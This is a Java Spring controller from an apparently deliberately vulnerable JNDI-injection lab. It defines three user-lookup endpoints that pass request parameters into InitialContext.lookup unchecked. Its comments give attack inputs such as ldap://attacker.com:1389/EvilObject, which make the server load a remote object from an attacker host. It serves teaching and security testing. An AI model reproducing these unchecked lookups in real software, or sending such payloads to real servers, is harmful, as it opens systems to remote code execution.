package com.jndilab.vuln.controller;

import com.jndilab.vuln.service.JndiLookupService;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.web.bind.annotation.*;

import javax.naming.InitialContext;
import javax.naming.NamingException;

/**
 * Business scenario: User directory lookup.
 * A corporate LDAP-based user profile service.
 * Three injection patterns in one controller.
 */
@RestController
@RequestMapping("/api/users")
public class UserController {

    @Autowired
    private JndiLookupService jndiService;

    /**
     * GET /api/users/lookup?username=xxx
     * Pattern: Suffix concatenation — "ldap://dir/cn=" + username + ",ou=users"
     * Expected: username="john" → ldap://dir/cn=john,ou=users
     * Attack:   username=",ou=users" → injects new URL components
     */
    @GetMapping("/lookup")
    public String lookupUser(@RequestParam String username) {
        try {
            Object result = new InitialContext()
                    .lookup("ldap://user-directory/cn=" + username + ",ou=users,dc=corp,dc=com");
            return "User found: " + result;
        } catch (NamingException e) {
            return "Lookup failed: " + e.getMessage();
        }
    }

    /**
     * GET /api/users/direct?url=xxx
     * Pattern: Full URL control.
     * Attack: url=ldap://attacker.com:1389/EvilObject
     */
    @GetMapping("/direct")
    public String directLookup(@RequestParam String url) {
        try {
            Object result = jndiService.direct(url);
            return "Result: " + result;
        } catch (NamingException e) {
            return "Direct lookup failed: " + e.getMessage();
        }
    }

    /**
     * GET /api/users/protocol?type=ldap&addr=attacker.com/EvilObject
     * Pattern: Protocol selection + address concatenation.
     * Attack: type=ldap&addr=attacker.com:1389/EvilObject
     */
    @GetMapping("/protocol")
    public String protocolLookup(@RequestParam String type,
                                 @RequestParam String addr) {
        try {
            Object result = jndiService.protocolLookup(type, addr);
            return "Protocol result: " + result;
        } catch (NamingException e) {
            return "Protocol lookup failed: " + e.getMessage();
        }
    }
}
